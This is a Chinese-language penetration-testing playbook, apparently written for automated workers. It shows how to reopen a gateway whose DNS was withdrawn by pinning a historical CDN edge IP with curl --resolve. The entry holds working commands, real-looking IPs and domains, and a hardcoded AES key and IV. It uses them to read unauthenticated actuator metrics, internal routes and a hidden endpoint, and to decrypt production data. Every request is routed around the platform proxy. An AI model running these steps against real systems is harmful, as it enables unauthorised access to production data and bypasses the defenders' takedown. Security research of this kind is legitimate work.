# 影子入口复活：DNS 已撤除 / CDN 回源仍存活

## 适用面与前置

- **场景**：从目标生产前端 bundle 的内联配置里发现一个 `baseApiUrl` / `apiDomain`（本例是一个标着 stg 的网关域名），该域名当前已无任何 DNS 记录，但它历史上走过 CDN。
- **价值**：防守方"把域名 DNS 撤了"不等于入口关了。CDN 边缘通常仍保留该 vhost 的回源配置，用**历史边缘 IP + SNI/Host 固定**即可继续访问后端，形成一个不依赖 DNS 的生产接口等价备用信道。
- **判据纪律**：环境名（stg / qa / edge / test）**不可当环境判据**——本例标 stg 的域名，后端自认和生产同一个对外域名，数据面与生产同库。必须用硬证据（self.href / health 逐字节 / 数据面 canonical 比对）判断实际环境。
- 零凭据、只读、间隔 ≥5s、**必须 `curl --noproxy '*'`**（走平台代理会得 000/TLS EOF 或被改写 body 的假阴性）。

## Step 0　从生产前端 bundle 取候选域名

在生产站点主 JS 包 / SSR 内联配置里 grep `baseApiUrl`、`apiDomain`、`apiUrls`、`gateway`，拿到不在运营中的域名。
（本例即从生产 H5 bundle 内联配置取到该 stg 环境网关域名。）

## Step 1　确认 DNS 层已下线（多解析器 + 权威 NS + DoH）

```bash
for r in 8.8.8.8 223.5.5.5 119.29.29.29 114.114.114.114 180.76.76.76 1.1.1.1; do
  echo "== $r"; dig +noall +comments +answer @$r iagw.example.com A
done
# 权威 NS
dig @<zone 的权威 NS> iagw.example.com A
dig @<zone 的权威 NS> iagw.example.com CNAME
dig @<zone 的权威 NS> iagw.example.com AAAA
# DoH
curl -s 'https://cloudflare-dns.com/dns-query?name=iagw.example.com&type=A' -H 'accept: application/dns-json'
curl -s 'https://doh.pub/dns-query?name=iagw.example.com&type=A' -H 'accept: application/dns-json'
# CT
# https://api.certspotter.com/v1/issuances?domain=iagw.example.com&include_subdomains=true&expand=dns_names
```

**判据**：A / AAAA / CNAME / HTTPS / SRV 全部 NODATA（NOERROR 且 answer 为空）+ CT 该主机零证书 ⇒ "DNS 层已下线"成立。

> ⚠ **必做阴性对照**：先打一个随机标签（如 `zzznotexist-<rand>.example.com`）。
> 本例该 zone 对随机标签同样返回 NOERROR/NODATA（泛解析式空响应），
> 因此 **NODATA 在本 zone 没有存在性判别力**，不能由 NODATA 推断"域名从未存在过"。
> 存在性只能靠 **被动 DNS** 与 **CT 日志** 确认。

## Step 2　被动 DNS 取历史解析（复活的关键输入）

- OTX / 同类被动 DNS：取该主机历史 A 记录与 CNAME。
  本例历史记录：`A=123.6.105.23`、`A=175.43.192.187`（AS4837），`CNAME→cdn.dnsv1.com`（网宿 CDN）。
- 逐个历史 IP 实测存活：本例 `123.6.105.23` 存活，`175.43.192.187` 超时已死（**不要反复重试已死 IP**）。
- CT 零证书只说明证书不在透明日志，**不代表服务不存在**。

## Step 3　复活：--resolve 固定边缘 IP（核心一步）

```bash
EDGE=123.6.105.23
curl -sS -D- --noproxy '*' --resolve iagw.example.com:443:$EDGE https://iagw.example.com/actuator
```

**判据（四条同时成立才算"影子入口存活"）**

1. `HTTP/2 200`
2. `Content-Type: application/vnd.spring-boot.actuator.v3+json`，body 为 `_links` JSON（不是 SPA 兜底页、不是 `{"code":404}` 包装）
3. `_links.self.href` 指向**后端真实对外域名**（本例 `http://gw.gwpg.cc/actuator`）——后端自己承认归属
4. `x-cache-lookup: Cache Miss` 且 `age: 0`（连同 `server: SLT-MID`）⇒ **实时回源**，不是 CDN 缓存副本

> 第 4 条是分水岭：如果拿到的是 Cache HIT 且 age 很大，你看到的只是缓存残留，
> "CDN 仍回源到活后端"这个结论**不成立**（见证伪条件）。

## Step 4　同后端硬证据

```bash
curl -sS -D- --noproxy '*' --resolve iagw.example.com:443:$EDGE https://iagw.example.com/actuator/health
curl -sS -D- --noproxy '*' --resolve iagw.example.com:443:$EDGE https://iagw.example.com/actuator/metrics/spring.cloud.gateway.requests
curl -sS -D- --noproxy '*' --resolve iagw.example.com:443:$EDGE https://iagw.example.com/actuator/metrics/spring.cloud.gateway.routes.count
curl -sS -D- --noproxy '*' --resolve iagw.example.com:443:$EDGE https://iagw.example.com/actuator/metrics/http.server.requests
```

本例实测读数：

- `/actuator/health` → `200 / 49B`
  `{"status":"UP","groups":["liveness","readiness"]}`
  **与生产网关同名端点逐字节同形**（49B + 同 body 是 rns-gateway 家族最好的识别指纹）。
- `/actuator/metrics/spring.cloud.gateway.requests` → `200 / 747B`
  - `application = [rns-gateway]`
  - `routeUri = [lb://rns-manage, lb://rns-game, lb://rns-payment, lb://rns-client, lb://rns-auth]`（5 条内部微服务路由）
  - `routeId` 同 5 项；`COUNT = 12474725`、`TOTAL_TIME = 369400.8`（1241 万次真实转发 ⇒ 不是空壳实例）
  - `httpStatusCode = [404, 200, 429, 400, 401]`（429 证明限流真实触发过，401 说明存在未公开鉴权入口）
- `/actuator/metrics/spring.cloud.gateway.routes.count` → `{"value":5.0}`，**与 routeUri 条数一致 ⇒ 拓扑读数自洽**
- `/actuator/metrics/http.server.requests` → `COUNT=18756277`，`uri` tag 里含
  `/meta/ver` 与隐藏高熵路径 `/<32hex>/<26 位随机串>`
  （前端 166 条 url 零引用，属后端真实流量路径）

> 注意：ACTUATOR 的**这一整套泄露本体**已有专门条目（同产品线生产/QA/边缘三实例），
> 本条不重复其利用，只把它当作"同后端"的判据使用。

## Step 5　同数据面（决定"读到的是不是生产数据"）

用前端内置的加密合约发**最小空 body / 单个 id**的只读请求，把解密体与生产同请求做 **canonical 全字段比对**。

本例合约（rns-client，取自前端 H5 bundle，属公开客户端合约、非用户凭据）：

- `body = base64(AES-128-CBC-Pkcs7(JSON, key=64xiq4pD8WQPKlG0, IV=key))`
- 头：`M: S2MF`、`Ct: 2`、`x-sys: 1`、`Content-Type: application/json`

```bash
# ① 契约探针（最便宜的一发）
POST https://iagw.example.com/rns-client/payment/counter/getProcessCount
→ 200 / 88B，解密 {"body":0,"msg":"成功","code":200,"success":true}
   （与生产逐字节同形 ⇒ key/IV/头族在影子入口上同样成立）

# ② 数据面比对（关键判据）
POST https://iagw.example.com/rns-client/activity/activityDetail  body 加密 {"id":"2097281750589767684"}
→ 200 / 1856B 密文，解密后 canonical JSON 与生产同请求比对：
   identical = True，1198 字符，only-mine=[]、only-prod=[]、DIFF fields=[]
→ ⇒ 同一数据面（同一会员/活动库），不是"同产品不同环境"
```

判据：**必须全字段 canonical 比对**，不能只比 `code` / `msg`。
只比状态码会把"同产品不同环境"误判成"同库"。

## Step 6　鉴权面是否弱化（决定要不要继续、也决定定级）

```bash
curl -sS -D- --noproxy '*' --resolve iagw.example.com:443:$EDGE https://iagw.example.com/rns-manage/
curl -sS -D- --noproxy '*' --resolve iagw.example.com:443:$EDGE https://iagw.example.com/rns-manage/login
```

本例实测：

- `/rns-manage/`、`/rns-manage/login` → `404 / 0B`、无 `content-type`、
  `x-trace-id: cb24a4493e818a18-v1.0.0`
- `/` → `200 / 0B`，无 trace

⇒ **与生产该前缀裸 404 同型**，而不是同产品 QA / 其它边缘实例的
`200 / 108B / code 5004「您的登录状态已失效」` 登录态信封。
⇒ 该实例**不是管理路由宿主**，后台管理面在此边缘未弱化。

**新指纹（可复用）**：本域 `x-trace-id` 格式是 `<16hex>-v1.0.0`（共 23 字符），
生产应用侧是纯 32hex ⇒ 可据此区分"网宿 CDN 边缘生成"与"后端应用生成"。
若某实例回 `<16hex>-v1.0.0` 且 body 空，说明该响应由 CDN 边缘自己产生，不代表后端存在该路由。

**分叉处理**：若 `/rns-manage/**` 回 `200 / 108B / 5004` ⇒ 该实例是管理入口真实宿主，
应升格另立条目（管理入口宿主定位法见同产品线 actuator 条目第 9 节），不要塞进本条的 low 定级。

## 判据汇总

| 目标 | 判据 |
|---|---|
| DNS 已下线 | 6 公共解析器 + 权威 NS + DoH 对 A/AAAA/CNAME/HTTPS/SRV 全 NODATA，CT 零证书 |
| 存在性（NODATA 不可信中） | 随机标签做阴性对照；存在性只靠被动 DNS + CT |
| 影子入口存活 | --resolve 后 200 + v3 media type + `_links`，且 `Cache Miss / age 0` |
| 同后端 | `_links.self.href` 指向生产对外域名；health 49B 逐字节同形 |
| 拓扑真实 | routes.count VALUE == routeUri 条数；COUNT 量级为千万级真实流量 |
| 同数据面 | 解密体 canonical 全字段比对 identical=True（零 DIFF） |
| 鉴权面未弱化 | `/rns-manage/**` 裸 404/0B + `<16hex>-v1.0.0` trace（非 5004 信封） |

## 失败常见原因 / 坑

1. **直接用域名 curl** → DNS 解析失败（不是封禁、不是 TLS 问题）。必须 `--resolve`。
2. **--resolve 端口与 URL 端口不一致** → curl 静默逃逸到真实 DNS，你会得到"看起来正常"的别家内容（详见 kb `curl-resolve-端口陷阱`）。
3. **走平台代理** → 000 / TLS EOF / body 被改写（假阴性）。全程 `--noproxy '*'`。
4. **拿 NODATA 当"域名不存在"** → 本 zone 是泛解析式空响应，随机标签同样 NODATA。
5. **反复重试已死的历史 IP** → 被动 DNS 里往往有多个历史 A，先逐个一发定生死。
6. **把 Cache HIT 当回源存活** → 必须看 `x-cache-lookup` 与 `age`。
7. **只比状态码/msg 就断言同数据面** → 必须 canonical 全字段比对。
8. **信环境名** → 标 stg 的域名可能直连生产库，必须用硬证据判定。
9. **看到 `/rns-manage` 404 就以为"没有管理入口"** → 该前缀在别的同族实例上可能回 5004 而真实挂载；本条只说明"这个边缘不是宿主"。

## 影响口径（low，诚实定级）

observed（只写看到什么）：

1. DNS 已撤除的生产边缘入口，经历史 CDN 边缘 IP + SNI 仍可完整访问生产后端
   ⇒ 防守方的"DNS 下线"处置被绕过；对验证方是不依赖 DNS 的生产接口等价备用信道。
2. 零凭据直读 actuator：5 条内部微服务路由（`lb://rns-*`）、1247 万次转发计数、
   1875 万次 http.server.requests 计数、隐藏高熵端点路径与运行时分组。
3. 同 AES 合约 + 同一数据面坐实（生产数据经该域零凭据可读）。

未自证（**不上调 severity**）：

- 未取得任何管理端业务响应（`/rns-manage/**` 404，与生产同型）。
- 未提交任何凭据/口令/验证码。
- 未触碰写语义（uploadFile / claim / jumpUrl 等未调用）。
- 业务接口响应内容与生产同库接口的既有发现重合，本条**只计"新增影子入口 + 边缘实例信息泄露"**，
  不重复计其数据泄露面。

## 证伪条件

- `123.6.105.23` 上该 vhost 实际返回 CDN 缓存副本（`Cache HIT`、age 很大）⇒
  "CDN 仍回源到活后端"不成立，只是缓存残留，本条结论降级为"缓存残留"。
- `actuator` 的 `self.href` / health 49B / routeUri 与目标生产不一致 ⇒ 不是同一后端。
- `activityDetail` canonical 比对出现 DIFF / only-mine 非空 ⇒ 不同数据面，
  不能据此说"生产数据可读"。
- `/rns-manage/**` 回 `200/108B/5004` 信封 ⇒ 该实例才是管理入口宿主，应转为另一条目（升格），
  本条"鉴权面未弱化"的结论作废。
- 域名重新解析并指向别处 ⇒ 本条结论过期，重测。

## 同批负面情报（供后续 worker）

- 直接用域名请求会 DNS 解析失败；`175.43.192.187` 已死勿重试。
- 本 zone 的 NODATA 无存在性判别力：随机标签同样 NOERROR/NODATA；
  存在性只能靠被动 DNS（OTX）与 CT（certspotter）日志。
- 同 zone 另有 `*.cftex.net` 泛域名证书与一个网关命名子域（2026-11-02 新签，certspotter），
  疑似第四个边缘实例——**仅登记资产、未探测**，是否正面探测交规划者决定。